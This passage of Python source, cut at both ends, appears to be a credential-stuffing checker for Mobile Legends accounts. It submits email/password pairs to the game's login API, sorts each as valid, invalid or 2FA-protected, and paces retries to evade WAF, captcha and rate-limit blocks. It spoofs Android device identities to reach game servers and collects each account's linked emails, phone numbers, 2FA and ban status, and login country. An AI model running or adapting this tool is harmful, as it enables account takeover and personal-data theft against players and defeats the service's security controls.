            for v in obj.values():
                if isinstance(v, str) and v.strip():
                    strings.append(v.strip())
                elif isinstance(v, (dict, list)):
                    walk(v, depth + 1)
        elif isinstance(obj, list):
            for v in obj:
                if isinstance(v, str) and v.strip():
                    strings.append(v.strip())
                elif isinstance(v, (dict, list)):
                    walk(v, depth + 1)

    walk(info)

    if plat == "whatsapp":
        for s in strings:
            d = s.replace('+', '').replace(' ', '')
            if d.isdigit() and len(d) >= 8:
                return s
        return "Linked"

    if plat in ("google", "moonton"):
        for s in strings:
            if "@" in s and "." in s and " " not in s:
                return s
        return "Linked"

    if plat == "tiktok":
        for s in strings:
            if "@" in s and "." in s:
                return s
        for s in strings:
            if s.isdigit() and len(s) >= 10:
                return s
        return "Linked"

    if plat == "facebook":
        for s in strings:
            if " " in s and "@" not in s and len(s) < 60:
                return s
        for s in strings:
            if s.isdigit() and 10 <= len(s) <= 20:
                return s

    for s in strings:
        if "@" in s and "." in s:
            return s
    for s in strings:
        d = s.replace('+', '').replace(' ', '')
        if d.isdigit() and len(d) >= 8:
            return s
    return strings[0] if strings else "Linked"


def parse_10208(res):
    out = {
        "binds": {},
        "verif_2fa": None,
        "last_login": 0,
        "last_login_country": "Unknown",
        "account_id": None,
        "country_num": None,
        "country_iso": "Unknown",
        "account_status": None,
    }
    entries = res.get(1)
    if isinstance(entries, list):
        for item in entries:
            if isinstance(item, dict):
                bind_id = str(item.get(0) or "")
                info = item.get(1) or {}
                plat = None
                for prefix, p in BIND_PREFIXES:
                    if bind_id.lower().startswith(prefix):
                        plat = p
                        break
                if plat:
                    out["binds"][plat] = _extract_bind_value(plat, bind_id, info)

    for tag_2fa in (10, 11, 12, 13):
        v = res.get(tag_2fa)
        if isinstance(v, int) and v in (0, 1):
            out["verif_2fa"] = bool(v)
            break

    c23 = res.get(23)
    if isinstance(c23, dict):
        cc = c23.get(0)
        if isinstance(cc, str) and len(cc) >= 2:
            out["last_login_country"] = cc.upper()
    elif isinstance(c23, str) and len(c23) >= 2:
        out["last_login_country"] = c23.upper()

    c18 = res.get(18)
    if isinstance(c18, int):
        out["country_num"] = c18
        out["country_iso"] = country_name_from_num(c18)

    c21 = res.get(21)
    if isinstance(c21, int):
        out["account_status"] = c21

    return out


# ═══════════════════════════════════════════════════════════════════
#  PLAYER DATA EXTRACTION
# ═══════════════════════════════════════════════════════════════════

def extract_player_data(result, role_info=None, creation_ts=0, bind_data=None):
    if not result or not result[0] or len(result[0]) == 0:
        return None
    try:
        player = result[0][0]
        nickname = player.get(2, "Unknown")
        player_id = player.get(0, "Unknown")
        server = player.get(1, "Unknown")
        level = player.get(3, "Unknown")

        skin_counts = {}
        skin_total = 0
        if role_info and isinstance(role_info, dict):
            tag_118 = role_info.get(118, {})
            if isinstance(tag_118, dict):
                skin_block = tag_118.get(4, {})
                if isinstance(skin_block, dict) and skin_block:
                    skin_counts = parse_skin_counts({4: skin_block})
                    skin_total = skin_counts.get("Total Skins", 0)
        if not skin_total:
            skin_total = player.get(83, 0)

        created_loc = extract_created_location(role_info, player)
        if created_loc["country"] != "Unknown":
            location_full = f"{created_loc['country']} ({created_loc['code'].upper()})"
            if created_loc["region"] or created_loc["city"]:
                extra = ", ".join(x for x in (created_loc["city"], created_loc["region"]) if x)
                if extra:
                    location_full += f" — {extra}"
        else:
            location_full = "NOT FOUND"

        last_login_ts = player.get(5, 0)
        last_logout_ts = player.get(4, 0)

        _MIN_TS = 1451577600
        _now = int(time.time())

        def _valid_ts_local(t):
            try:
                t = int(t)
            except (TypeError, ValueError):
                return False
            return _MIN_TS <= t <= _now + 86400

        if _valid_ts_local(creation_ts):
            creation_date = format_timestamp_full(creation_ts)
        else:
            loc_ts = None
            if isinstance(role_info, dict):
                loc144 = role_info.get(144)
                if isinstance(loc144, dict):
                    for v in loc144.values():
                        if isinstance(v, dict):
                            t = v.get(2)
                            if _valid_ts_local(t):
                                loc_ts = t
                                break
            creation_date = format_timestamp_full(loc_ts) if loc_ts else "N/A"

        last_login_str = format_timestamp_full(last_login_ts) if _valid_ts_local(last_login_ts) else "N/A"
        last_logout_str = format_timestamp_full(last_logout_ts) if _valid_ts_local(last_logout_ts) else "N/A"

        squad_icon = player.get(31, "")
        squad_name_raw = player.get(30, "")
        squad_name = squad_name_raw.replace("`", "").strip() if isinstance(squad_name_raw, str) else ""
        squad = f"{squad_icon} {squad_name}".strip() if squad_name else "—"
        squad_id = 0
        if role_info and isinstance(role_info, dict):
            squad_id = role_info.get(34, 0)
        if not squad_id:
            squad_id = player.get(34, player.get(28, 0))

        tag_95 = player.get(95)
        tag_8 = player.get(8)
        high_rank = map_rank(tag_95) if tag_95 is not None else "Unknown"
        current_rank = map_rank(tag_8) if tag_8 is not None else "Unknown"

        achievement_points = 0
        if role_info and isinstance(role_info, dict):
            achievement_points = role_info.get(148, 0) or role_info.get(149, 0)
        if not achievement_points:
            achievement_points = player.get(7, 0)

        collector_point = 0
        if role_info and isinstance(role_info, dict):
            tag_118 = role_info.get(118, {})
            if isinstance(tag_118, dict):
                c1 = tag_118.get(1)
                if isinstance(c1, int) and c1 > 0:
                    collector_point = c1
            if not collector_point:
                coll = role_info.get(129)
                if isinstance(coll, dict):
                    collector_point = coll.get(0, 0) or 0
        collector_tier = map_collector_point(collector_point)

        tag_91 = player.get(91, [])
        hero_history = get_hero_history(tag_91) if tag_91 else ["Private / Not Available"]

        rating_score = player.get(9, 0)
        followers = 0
        popularity = player.get(14, 0)
        likes = 0
        if role_info and isinstance(role_info, dict):
            followers = role_info.get(23, 0) or 0
            likes = role_info.get(24, 0) or 0
        if not followers:
            followers = player.get(15, 0)
        if not likes:
            likes = player.get(61, 0)

        total_matches = 0
        win_count = 0
        ranked_matches = 0
        if role_info and isinstance(role_info, dict):
            total_matches = role_info.get(22, 0) or 0
            ranked_matches = role_info.get(77, 0) or 0
            win_count = role_info.get(78, 0) or 0
        if not total_matches:
            total_matches = player.get(17, 0) or 0

        wr_denom = ranked_matches if ranked_matches > 0 else total_matches
        if wr_denom > 0 and win_count > 0:
            wr_val = win_count / wr_denom * 100
            if 0 < wr_val <= 100:
                win_rate = f"{wr_val:.1f}%"
            else:
                win_rate = "N/A"
        else:
            win_rate = "N/A"

        binds = bind_data.get("binds", {}) if bind_data else {}
        v2l_raw = bind_data.get("verif_2fa", None) if bind_data else None
        last_login_country_from_bind = bind_data.get("last_login_country", "Unknown") if bind_data else "Unknown"
        last_login_country = player.get(87, "Unknown")
        if last_login_country_from_bind and last_login_country_from_bind != "Unknown":
            last_login_country = last_login_country_from_bind

        # Ban decision is made in get_player_info() from the correct packets.
        ban_info = {}
        is_banned = False

        advanced = {}
        if role_info and isinstance(role_info, dict):
            tag117 = role_info.get(117)
            sub_active = False
            if isinstance(tag117, dict):
                sub_active = bool(tag117.get(0, 0))
            advanced = {
                'signature':           role_info.get(24, '') or '',
                'status_message':      role_info.get(18, '') or '',
                'avatar_id':           role_info.get(20, 0) or 0,
                'savage_count':        role_info.get(65, 0) or 0,
                'maniac_count':        role_info.get(64, 0) or 0,
                'legendary_count':     role_info.get(63, 0) or 0,
                'mvp_count':           role_info.get(62, 0) or 0,
                'streak_record':       role_info.get(75, 0) or 0,
                'vip_flag':            role_info.get(108, 0) or 0,
                'subscription_active': sub_active,
                'subscription_expiry': format_timestamp_full(role_info.get(50, 0)) if role_info.get(50) else 'N/A',
                'account_age_tier':    role_info.get(133, 0) or 0,
                'hero_win_rates':      _parse_top_heroes(role_info.get(82, [])),
                'season_history':      _parse_season_history(role_info.get(150, [])),
                'hero_usage':          _parse_hero_usage(role_info.get(143, [])),
                'equipped_heroes':     [HERO_ID_MAP.get(h, f"Unknown({h})") for h in (role_info.get(28, []) or [])],
                'equipped_skins':      role_info.get(29, []) or [],
                'lucky_credits':       role_info.get(47, 0) or 0,
                'hero_power':          role_info.get(66, 0) or 0,
                'profile_updated':     format_timestamp_full(role_info.get(69, 0)) if role_info.get(69) else 'N/A',
                'achievement_tier':    role_info.get(93, 0) or 0,
                'achievement_total':   role_info.get(96, 0) or 0,
            }
        advanced['all_roles'] = _parse_all_roles(result)
        advanced['server_name'] = _parse_server_name(result)
        advanced['country_num'] = bind_data.get('country_num') if bind_data else None
        advanced['country_iso_num'] = bind_data.get('country_iso', 'Unknown') if bind_data else 'Unknown'
        advanced['account_status'] = bind_data.get('account_status') if bind_data else None

        return {
            'status': 'success',
            'banned': is_banned,
            'ban_info': ban_info,
            'binds': binds,
            'data': {
                'basic_info': {
                    'nickname': nickname, 'player_id': player_id, 'server': server,
                    'level': level, 'skin_count': skin_total,
                    'hero_count': (role_info.get(9, 0) if isinstance(role_info, dict) else 0),
                },
                'skin_info': {'skin_breakdown': skin_counts},
                'location_info': {
                    'location': location_full,
                    'created_country_code': created_loc["code"].upper() or "??",
                    'created_country': created_loc["country"],
                    'created_region': created_loc["region"] or "—",
                    'created_city': created_loc["city"] or "—",
                    'last_login': last_login_str,
                    'last_logout': last_logout_str,
                    'last_login_country': last_login_country,
                    'create_account_country': created_loc["country"],
                },
                'game_info': {
                    'current_rank': current_rank, 'high_rank': high_rank,
                    'achievement_points': achievement_points, 'squad': squad,
                    'squad_id': squad_id, 'hero_history': hero_history,
                    'matches': total_matches, 'ranked_matches': ranked_matches,
                    'win_rate': win_rate,
                },
                'collector_info': {
                    'collector_point': collector_point, 'collector_tier': collector_tier,
                    'collector_rank': 0,
                },
                'security_info': {
                    'v2l_status': 'Yes' if v2l_raw is True else ('No' if v2l_raw is False else 'Unknown'),
                },
                'extra_info': {
                    'rating_score': rating_score, 'followers': followers,
                    'popularity': popularity, 'likes': likes,
                    'creation_date': creation_date,
                    'win_count': win_count, 'total_battles': total_matches,
                },
                'advanced_info': advanced,
            },
        }
    except Exception:
        return None


# ═══════════════════════════════════════════════════════════════════
#  DEVICE MANAGER
# ═══════════════════════════════════════════════════════════════════

_DEVICE_MIN_LEN = 88


class DeviceManager:
    def __init__(self, devices_file: str = None):
        if not devices_file:
            p = os.path.join(_HERE, "devices.txt")
            devices_file = p if os.path.isfile(p) else "devices.txt"
        self.devices = self._load(devices_file)
        self.lock = threading.Lock()
        self.failed_devices = set()
        self.device_usage = defaultdict(int)

    @staticmethod
    def _load(filename: str):
        devices = []
        seen = set()
        try:
            with open(filename, 'r', encoding='utf-8') as f:
                for line in f:
                    line = line.strip()
                    if line.startswith('and_') and len(line) >= _DEVICE_MIN_LEN and line not in seen:
                        seen.add(line)
                        devices.append(line)
        except FileNotFoundError:
            pass
        except UnicodeDecodeError:
            pass
        if not devices:
            devices = [
                "and_33c9084d10d104e2e0e95288782a92ff3h0ixfjcdk5dm3i9deffa6fb-7f6c-4b46-bcc3-a52ab97c367c",
                "and_8f0f0f0f0f0f0f0f0f0f0f0f0f0f0f0f0123456789abcdef01234567-0123-4567-89ab-cdef0123",
            ]
        return devices

    def get_next_device(self, exclude_device=None):
        with self.lock:
            if not self.devices:
                return None
            for _ in range(min(100, len(self.devices))):
                dev = random.choice(self.devices)
                if dev != exclude_device and dev not in self.failed_devices:
                    self.device_usage[dev] += 1
                    return dev
            if self.failed_devices:
                self.failed_devices.clear()
            for dev in self.devices:
                if dev != exclude_device:
                    self.device_usage[dev] += 1
                    return dev
            dev = self.devices[0]
            self.device_usage[dev] += 1
            return dev

    def mark_device_failure(self, device_id):
        with self.lock:
            self.failed_devices.add(device_id)


# ═══════════════════════════════════════════════════════════════════
#  GAME CONNECTION (SDP SOCKET)
# ═══════════════════════════════════════════════════════════════════

def _aes_decrypt(data: bytes) -> bytes:
    """CBC decrypt that copes with both padded and 1-byte-prefixed payloads."""
    if not data:
        return data
    candidates = []
    if len(data) % 16 == 0:
        candidates.append(data)
    if len(data) > 1 and (len(data) - 1) % 16 == 0:
        candidates.append(data[:-1])
    if not candidates:
        return data
    last_err = None
    for buf in candidates:
        try:
            pt = AES.new(AES_KEY, AES.MODE_CBC, iv=AES_IV).decrypt(buf)
        except Exception as exc:
            last_err = exc
            continue
        if pt:
            pad = pt[-1]
            if 1 <= pad <= 16 and pt.endswith(bytes([pad]) * pad):
                return pt[:-pad]
        return pt.rstrip(b'\x00')
    if last_err is not None:
        raise last_err
    return data


class BaseConnection:
    def __init__(self, host, port):
        self.host = host
        self.port = port
        self.sequence = 1
        self.socket = None
        self.queue_data = b''

    def __enter__(self):
        self.connect()
        return self

    def __exit__(self, *_):
        self.cleanup()

    def connect(self):
        self.socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.socket.settimeout(6)
        self.socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.socket.connect((self.host, self.port))

    def cleanup(self):
        if self.socket:
            try:
                self.socket.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, struct.pack('ii', 1, 0))
                self.socket.close()
            except Exception:
                pass
            self.socket = None
            self.sequence = 1

    def send_data(self, cmd_id, sdp):
        packet = SdpStruct({0: cmd_id, 1: self.sequence, 5: sdp.data}).data
        buf = zstd.compress(packet)
        flags = (len(buf) + 4) | (16 << 24)
        self.socket.sendall(flags.to_bytes(4, 'big') + buf)
        self.sequence += 1

    def recv_data(self):
        try:
            while len(self.queue_data) < 4:
                try:
                    data = self.socket.recv(4096)
                    if not data:
                        return None, None
                    self.queue_data += data
                except socket.timeout:
                    return -1, None

            flags = int.from_bytes(self.queue_data[:4], 'big')
            size = flags & 0xFFFFFF
            ctype = flags >> 24

            wait_count = 0
            while len(self.queue_data) < size:
                try:
                    data = self.socket.recv(4096)
                    if not data:
                        return None, None
                    self.queue_data += data
                    wait_count = 0
                except socket.timeout:
                    wait_count += 1
                    if wait_count >= 1:
                        return -1, None

            data = self.queue_data[4:size]
            self.queue_data = self.queue_data[size:]

            if ctype == 1:
                data = zlib.decompress(data)
            elif ctype == 16:
                data = zstd.decompress(data)
            elif ctype == 2:
                data = _aes_decrypt(data)
            elif ctype == 3:
                data = zlib.decompress(_aes_decrypt(data))
            elif ctype == 18:
                data = zstd.decompress(_aes_decrypt(data))

            result = SdpStruct(data)
            cmd = result.get(0)
            if cmd is None:
                return None, None
            res = result.get(6)
            if res is None:
                res = result.get(5)
            if res is None:
                return cmd, None
            if isinstance(res, bytes):
                try:
                    return cmd, SdpStruct(res)
                except Exception:
                    return cmd, None
            if isinstance(res, SdpStruct):
                return cmd, res
            if isinstance(res, dict):
                return cmd, SdpStruct(res)
            return cmd, None
        except socket.timeout:
            return -1, None
        except Exception:
            return None, None


class GameConnection(BaseConnection):
    LOGIN_HOST = 'global-login.ml.youngjoygame.com'
    LOGIN_PORT = 30021

    def __init__(self, device_id, device_model=None, device_manager=None):
        super().__init__(self.LOGIN_HOST, self.LOGIN_PORT)
        self.device_id = device_id
        self.device_model = device_model or random.choice(DEVICE_MODELS)
        self.device_manager = device_manager
        parts = self.device_id.split('_')
        di = '_'.join(parts[1:]) if len(parts) >= 2 else device_id
        self.imei_md5 = di[:32] if len(di) >= 32 else di
        self.android_id = di[32:48] if len(di) >= 48 else ""
        self.advertising_id = di[48:] if len(di) > 48 else ""
        self.channel = 'and_usa'
        self.client_version = '2.2.16.1235.1'
        self.account_id = 0
        self.session_key = ''
        self.zone_id = 0
        self.game_server_host = ''
        self.game_server_port = 0
        self.creation_ts = 0
        self._ban_info = {}
        self._account_packet = {}

    def login_to_login_server(self):
        try:
            if self.host != self.LOGIN_HOST or self.port != self.LOGIN_PORT:
                self.cleanup()
                self.host = self.LOGIN_HOST
                self.port = self.LOGIN_PORT
                self.connect()

            self.send_data(1, SdpStruct({
                0: self.device_id,
                1: (f'gps_adid={self.advertising_id}'
                    f'&android_id={self.android_id}'
                    f'&device_unique_id={self.imei_md5}'),
                2: self.client_version,
                3: self.channel,
                4: 'en',
            }))

            for _ in range(8):
                cmd, res = self.recv_data()
                if cmd is None or cmd == -1:
                    break
                if cmd != 2 or not res:
                    continue
                self.account_id = res.get(0)
                self.session_key = res.get(1)
                z = res.get(2)
                if hasattr(z, 'get'):
                    self.zone_id = z.get(0) or 0
                elif isinstance(z, (list, tuple)) and z:
                    self.zone_id = z[0]
                else:
                    self.zone_id = z or 0
                self.creation_ts = res.get(19, 0)
                if self.account_id is not None and self.session_key:
                    return True
                break
        except Exception:
            pass
        return False

    def get_game_server(self):
        try:
            req = SdpStruct({
                0: self.account_id, 1: self.session_key, 2: self.client_version,
                5: self.zone_id, 6: self.channel,
            })
            self.send_data(5, req)
            for _ in range(8):
                cmd, res = self.recv_data()
                if cmd is None or cmd == -1:
                    break
                if cmd == 6 and res:
                    host_port = res.get(1) if hasattr(res, 'get') else res[1]
                    self.game_server_host, port_str = str(host_port).split(':')
                    self.game_server_port = int(port_str)
                    return True
        except Exception:
            pass
        return False

    def send_full_handshake(self):
        imei = self.imei_md5 or "cd9e459ea708a948d5c2f5a6ca8838cf"
        android = self.android_id or "40402096431284f7"
        adid = self.advertising_id or "bb98bf3e-b1fc-4674-871e-69facc8d230b"
        md5_android = hashlib.md5(android.encode()).hexdigest()
        self.send_data(10101, SdpStruct({
            0: 109, 1: self.channel, 2: 2,
            3: "Xiaomi 2311DRK48G-ARM64", 4: "id", 5: 3350000, 6: 11312, 7: "ID",
            8: self.device_id, 9: "2712,1220", 10: android, 11: "", 12: "",
            13: adid, 15: "Android OS 16;BP2A.250605.031.A3",
            16: "2019-2.01.0055.06", 17: "PT. Mora Telematika Indonesia",
            18: "", 19: "", 20: 4, 21: 4, 22: 1, 23: "", 24: "2019",
            25: SdpStruct({0: "Xiaomi 2311DRK48G", 1: "mt6897",
                          2: "Mali-G615 MC6", 3: 11311, 4: 1}),
            26: ("5VzkLULne5wuGsB/HKdx8He+daKmVS91aJpCVRESeX/SzwYOwDGXPpxZbPmzF3C"
                 "gAgRbcY121Q7N4jNPMbPm9F2Y20"),
            27: self.client_version, 28: self.client_version, 29: "7674339640889247237",
            30: imei, 31: md5_android, 32: 1,
            33: SdpStruct({0: "android", 1: "", 2: "", 3: adid, 4: android,
                         5: "8a6960f8-2e07-dc69-43c8-adba0f54e751",
                         6: md5_android, 7: "", 8: ""}),
            34: "com.mobile.legends", 36: SdpStruct({}), 37: 1,
            38: "eed02fd724943f3bd18fbb783135bb2c", 39: 1787037771, 40: 55,
            42: "", 43: "0885b2c1-8726-45c9-a0d4-a0df77fe9541", 44: "55",
            49: ["System_SurpriseCard", "System_MainInterface2024"],
            50: 4, 51: 986, 52: "dbf30aec6de265bc7f985a10b5ffa369", 54: "",
            58: 2, 59: "",
        }))

    def connect_to_game_server(self, max_retries=2):
        for attempt in range(max_retries):
            try:
                self.cleanup()
                self.host = self.game_server_host
                self.port = self.game_server_port
                self.connect()

                self.send_data(10001, SdpStruct({
                    0: self.account_id, 1: self.session_key, 2: self.zone_id,
                    4: self.client_version, 13: self.channel, 15: self.device_id,
                }))
                self.send_full_handshake()

                for _ in range(20):
                    cmd, res = self.recv_data()
                    if cmd is None:
                        break
                    if cmd == 20001 and isinstance(res, (dict, SdpStruct)):
                        try:
                            self._ban_info = inspect_ban(dict(res))
                        except Exception:
                            pass
                        continue
                    if cmd == 10002:
                        dead = False
                        try:
                            self.socket.settimeout(0.35)
                            for _ in range(6):
                                c2, r2 = self.recv_data()
                                if c2 is None:
                                    dead = True
                                    break
                                if c2 == 20001 and isinstance(r2, (dict, SdpStruct)):
                                    try:
                                        self._ban_info = inspect_ban(dict(r2))
                                    except Exception:
                                        pass
                                if c2 == -1:
                                    break
                        except Exception:
                            pass
                        try:
                            self.socket.settimeout(6)
                        except Exception:
                            pass
                        if dead:
                            break
                        return True
                    if cmd == -1:
                        break
                if attempt < max_retries - 1:
                    time.sleep(1)
            except Exception:
                if attempt < max_retries - 1:
                    time.sleep(1)
        return False

    def get_account_info(self, guid, session, account_type="and"):
        try:
            payloads = [
                SdpStruct({0: f"mt-{account_type}_{guid}",
                           1: f"token={session}&name=&id={guid}&nid=", 2: 0}),
                SdpStruct({0: f"mt-{account_type}_{guid}",
                           1: f"token={session}", 2: 0}),
                SdpStruct({0: str(guid), 1: session, 2: 0}),
            ]
            for req in payloads:
                self.send_data(10207, req)
                for _ in range(6):
                    cmd, res = self.recv_data()
                    if cmd is None or cmd == -1:
                        break
                    if cmd == 10208 and res:
                        self._account_packet = dict(res)
                        return res
        except Exception:
            pass
        return None

    def get_highest_level_role(self, account_result):
        if not account_result:
            return None, None
        role_list = account_result.get(2)
        if not role_list:
            return None, None
        highest_role = None
        highest_level = 0
        for role in role_list:
            if isinstance(role, SdpStruct):
                zone = role.get(0, 0)
                rid = role.get(1, 0)
                lvl = role.get(3, 0)
            else:
                zone = role[0] if len(role) > 0 else 0
                rid = role[1] if len(role) > 1 else 0
                lvl = role[3] if len(role) > 3 else 0
            if lvl > highest_level:
                highest_level = lvl
                highest_role = (rid, zone)
        return highest_role if highest_role else (None, None)

    def get_role_detail(self, role_id, zone_id=0):
        try:
            self.send_data(11153, SdpStruct({1: role_id}))
            tc = 0
            for _ in range(16):
                cmd, res = self.recv_data()
                if cmd is None:
                    return None
                if cmd in (20001, 20002, 11191):
                    continue
                if cmd == -1:
                    tc += 1
                    if tc >= 3:
                        break
                    continue
                if cmd == 11154:
                    return res
        except Exception:
            pass
        return None

    def get_role_info(self, role_id, zone_id):
        try:
            self.send_data(10143, SdpStruct({0: role_id, 1: zone_id}))
            tc = 0
            while tc < 2:
                cmd, res = self.recv_data()
                if cmd is None:
                    break
                if cmd == -1:
                    tc += 1
                    break
                if cmd == 10144:
                    return res
        except Exception:
            pass
        return None


def get_player_info(guid, session, device_manager, max_device_retries=20):
    used_devices = []
    for attempt in range(1, max_device_retries + 1):
        exclude = used_devices[-1] if used_devices else None
        device_id = device_manager.get_next_device(exclude)
        if not device_id:
            break
        used_devices.append(device_id)
        conn = None
        try:
            conn = GameConnection(device_id=device_id, device_manager=device_manager)
            conn.connect()
            if not conn.login_to_login_server():
                conn.cleanup()
                continue
            if not conn.get_game_server():
                conn.cleanup()
                continue
            if not conn.connect_to_game_server():
                conn.cleanup()
                continue

            result = conn.get_account_info(guid, session, "and")
            if not result:
                result = conn.get_account_info(guid, session, "ios")
            if not result:
                conn.cleanup()
                continue

            role_id, zone_id = conn.get_highest_level_role(result)
            if not role_id:
                conn.cleanup()
                continue

            role_detail = conn.get_role_detail(role_id)
            if not role_detail:
                conn.cleanup()
                continue
            role_info = conn.get_role_info(role_id, zone_id)

            bind_data = parse_10208(result)
            player_data = extract_player_data(role_detail, role_info, conn.creation_ts, bind_data)
            if not player_data:
                conn.cleanup()
                continue

            # --- authoritative ban detection -------------------------
            banned = False
            ban_reason = ""
            ban_code = None

            # 1) 20001 handshake packet (kick / notify) — strongest signal
            if getattr(conn, "_ban_info", None):
                # _ban_info already came from is_banned-style scan
                hb = conn._ban_info
                if hb.get("ban_code") is not None or hb.get("ban_flag"):
                    banned = True
                    ban_code = hb.get("ban_code")
                    ban_reason = hb.get("ban_reason", "")

            # 2) 10208 account-info packet
            if not banned and conn._account_packet:
                b, r, c = is_banned_from_packet(conn._account_packet)
                if b:
                    banned, ban_reason, ban_code = True, r, c

            # 3) 11154 role detail — trust only explicit ban_status/valid code
            if not banned:
                b, r, c = is_banned_from_packet(dict(role_detail))
                if b:
                    banned, ban_reason, ban_code = True, r, c

            if banned:
                player_data["banned"] = True
                player_data["ban_info"] = {
                    "ban_code": ban_code,
                    "ban_reason": ban_reason or _resolve_ban_reason(ban_code, ""),
                }
            else:
                player_data["banned"] = False
                player_data["ban_info"] = {}

            v2l_parsed = player_data['data']['security_info'].get('v2l_status', 'Unknown')
            player_data['v2l_status'] = v2l_parsed
            player_data['device_used'] = device_id
            player_data['attempts'] = attempt
            player_data['role_id'] = role_id
            player_data['zone_id'] = zone_id

            conn.cleanup()
            return player_data
        except Exception:
            if conn:
                conn.cleanup()
            continue
    return None


# ═══════════════════════════════════════════════════════════════════
#  HTTP LOGIN (WAF solver)
# ═══════════════════════════════════════════════════════════════════

API_URL = 'https://accountmtapi.mobilelegends.com/'
LOGIN_PAGE = 'https://mtacc.mobilelegends.com/v3.0/inapp/loginbyemail'
FETCH_HEADERS = {
    "Content-Type": "application/json",
    "Accept": "application/json, text/plain, */*",
    "X-Requested-With": "com.mobile.legends",
    "Referer": LOGIN_PAGE,
    "Origin": "https://mtacc.mobilelegends.com",
}

HEADLESS = True
NUM_CONTEXTS = 3
INFO_WORKERS = 3
INFO_TIMEOUT = 120.0
DO_LOGIN_TIMEOUT = 45.0
BATCH_RESET_ACCOUNTS = 25
RETRY_PAUSE = 0.3
_2FA_CODES = {1086, 1087, 1088, 1089, 1090}

# Response-code buckets (login endpoint).
_SUCCESS_CODES = {0, 200}
_INVALID_CODES = {1005, 1102, 1201, 1202, 3301, 3302}
_WAF_CODES     = {-1, -2, 429, 1013, 1015}
_SIGN_CODES    = {1006, 1007, 1008, 1010, 1100}

_INVALID_HINTS = (
    "incorrect", "wrong password", "wrong account", "not exist", "doesn't exist",
    "does not exist", "no such", "not found", "unregistered", "invalid account",
    "invalid password", "account or password", "password error", "user not",
    "not registered", "account not",
)

_WAF_HINTS = (
    "captcha", "waf", "freq", "too many", "too frequent", "busy", "try again",
    "try later", "rate limit", "blocked", "forbidden", "denied", "risk",
)

# Field-name aliases seen across the different MLBB account endpoints.
_GUID_KEYS = {
    "guid", "accountid", "accid", "aid", "uid", "userid", "playerid",
    "roleid", "accountguid",
}
_SESSION_KEYS = {
    "session", "sess", "sessionkey", "sessionid", "skey", "sessiontoken",
    "accesstoken", "token",
}

# Debug: keep the first N raw responses so a failure is diagnosable.
DEBUG_SAMPLES = 25
_debug_written = [0]

MAX_LOGIN_CYCLES       = 3
MAX_RECHECK_PASSES     = 2
RECHECK_BASE_DELAY     = 2.0
WORKER_COOLDOWN_BASE   = 4.0
WORKER_COOLDOWN_MAX    = 20.0
COOLDOWN_TRIGGER_BURST = 5
GLOBAL_COOLDOWN_BASE   = 8.0
GLOBAL_COOLDOWN_MAX    = 45.0
WAF_RATE_THRESHOLD     = 0.55
WAF_RATE_WINDOW        = 40

OUTPUT_DIR = os.path.join(_HERE, 'output')
os.makedirs(OUTPUT_DIR, exist_ok=True)


def _md5(t):
    return hashlib.md5(t.encode("utf-8")).hexdigest().lower()


def _sign_op(op, params, with_country=True):
    p = dict(params)
    if with_country:
        p["country"] = ""
    parts = "".join(
        f"{k}={p[k]}&" for k in sorted(p)
        if p[k] is not None and k not in ("only_check", "sms_type")
    )
    return _md5(parts + f"op={op}")


def _make_payload(email, password, variant=0):
    """variant 0/1/2 = the three signing conventions seen in the wild.

    Some builds sign `account+country+md5pwd`, others sign `account+md5pwd`
    and omit `country` from params entirely. Sending the wrong one gets a
    sign-rejected code back for *every* account, which looks exactly like a
    WAF block on the dashboard.
    """
    p = {"account": email, "md5pwd": _md5(password)}
    if variant == 2:
        body_params = dict(p)
    else:
        body_params = dict(p, country="")
    return json.dumps({
        "op": "new_login_pwd",
        "sign": _sign_op("new_login_pwd", p, with_country=(variant == 0)),
        "params": body_params,
        "lang": "en",
    }, separators=(",", ":"))


def _dummy_payload():
    return _make_payload("waf_probe@example.com", "000000")


def _norm_key(k) -> str:
    return str(k).lower().replace("_", "").replace("-", "").replace(" ", "")


def _try_json(txt):
    """Parse a response body, tolerating BOM / junk prefix / double encoding."""
    if isinstance(txt, (dict, list)):
        return txt
    s = str(txt or "").strip().lstrip("\ufeff")
    if not s:
        return None
    cands = [s]
    i, j = s.find("{"), s.rfind("}")
    if i > 0:
        cands.append(s[i:])
        if j > i:
            cands.append(s[i:j + 1])
    for cand in cands:
        try:
            v = json.loads(cand)
        except Exception:
            continue
        for _ in range(3):
            if isinstance(v, str) and v.strip()[:1] in ("{", "["):
                try:
                    v = json.loads(v)
                    continue
                except Exception:
                    pass
            break
        return v
    return None


def _deep_get(obj, keys, depth=0, max_depth=8, min_len=1):
    """First non-empty scalar stored under any of `keys` (case/format-insensitive)."""
    if depth > max_depth or not isinstance(obj, (dict, list)):
        return ""
    pairs = obj.items() if isinstance(obj, dict) else enumerate(obj)
    for k, v in pairs:
        if not isinstance(k, str) or _norm_key(k) not in keys:
            continue
        if isinstance(v, bool) or not isinstance(v, (str, int, float)):
            continue
        sv = str(v).strip()
        if len(sv) >= min_len and sv.lower() not in ("none", "null", "false", "true"):
            return sv
    pairs = obj.items() if isinstance(obj, dict) else enumerate(obj)
    for _k, v in pairs:
        if isinstance(v, (dict, list)):
            got = _deep_get(v, keys, depth + 1, max_depth, min_len)
            if got:
                return got
    return ""


def _is_2fa_response(code, msg, data, raw_dict):
    try:
        ci = int(code) if code is not None else None
    except (TypeError, ValueError):
        ci = None
    if ci in _2FA_CODES:
        return True
    low = (msg or "").lower()
    compact = low.replace(" ", "").replace("_", "")
    if ("needemailcode" in compact
            or ("email" in low and ("code" in low or "verif" in low))
            or data.get("need_email_code") is True
            or raw_dict.get("need_email_code") is True):
        return True
    return False


def classify(text):
    """Map one raw login response to (status, payload).

    status: valid | invalid | 2fa | retry | waf | error
    Only `retry` / `waf` are real throttling; `error` means "we did not
    understand the response" and must never be counted as a WAF hit.
    """
    raw = "" if text is None else str(text)
    s = raw.strip().lstrip("\ufeff")
    if not s:
        return ("retry", {"message": "empty_response"})

    d = _try_json(s)
    if not isinstance(d, dict):
        low = s.lower()
        if ("aliyuncaptcha" in low or "slider" in low
                or "<html" in low or "cloudflare" in low or "!doctype" in low):
            return ("waf", {"message": "waf_html_slider", "raw": s[:200]})
        return ("retry", {"message": f"non_json_{len(s)}b", "raw": s[:200]})

    code = d.get("code", d.get("status", d.get("ret")))
    msg = str(d.get("message") or d.get("msg") or d.get("error") or "").strip()
    low_msg = msg.lower()

    data = d.get("data")
    if isinstance(data, str):
        data = _try_json(data)
    if not isinstance(data, dict):
        data = {}

